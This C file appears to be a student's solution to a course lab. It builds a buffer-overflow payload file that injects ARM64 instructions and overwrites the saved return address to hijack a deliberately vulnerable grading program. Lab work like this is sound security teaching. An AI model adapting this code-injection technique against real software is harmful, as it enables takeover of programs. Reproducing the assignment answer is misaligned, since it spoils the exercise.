/*--------------------------------------------------------------------*/
/* createdataA.c                                                      */
/* Author: Vincent Liu, Rashmiya Hasan                                */
/*--------------------------------------------------------------------*/

#include <stdio.h>
#include "miniassembler.h"

int main() {
    FILE* psFile;
    unsigned int adrCode;
    unsigned int movCode;
    unsigned int storeCode;
    unsigned int branchCode;
    unsigned long targetAddr = 0x420068;
    int buffer;
    char name[] = "Vince & Rash";

    psFile = fopen("dataA", "w");

    fwrite(&name, sizeof(char), sizeof name, psFile);

    for (buffer = 13; buffer < 16; buffer++) {
        fputc(0x41, psFile);
    }

    adrCode = MiniAssembler_adr(0, 0x420044, 0x420068);
    fprintf(stderr, "adrCode = 0x%08x\n", adrCode);
    fwrite(&adrCode, sizeof(unsigned int), 1, psFile);

    movCode = MiniAssembler_mov(1, 65);
    fwrite(&movCode, sizeof(unsigned int), 1, psFile);

    storeCode = MiniAssembler_strb(1, 0);
    fwrite(&storeCode, sizeof(unsigned int), 1, psFile);

    branchCode = MiniAssembler_b(0x40089c, 0x420074);
    fwrite(&branchCode, sizeof(unsigned int), 1, psFile);

    for (buffer = 32; buffer < 48; buffer++) {
        fputc('A', psFile);
    }

    /*writes the new x30 address into the 48th byte*/
    fwrite(&targetAddr, sizeof(unsigned long), 1, psFile);

    fclose(psFile);

    return 0;
}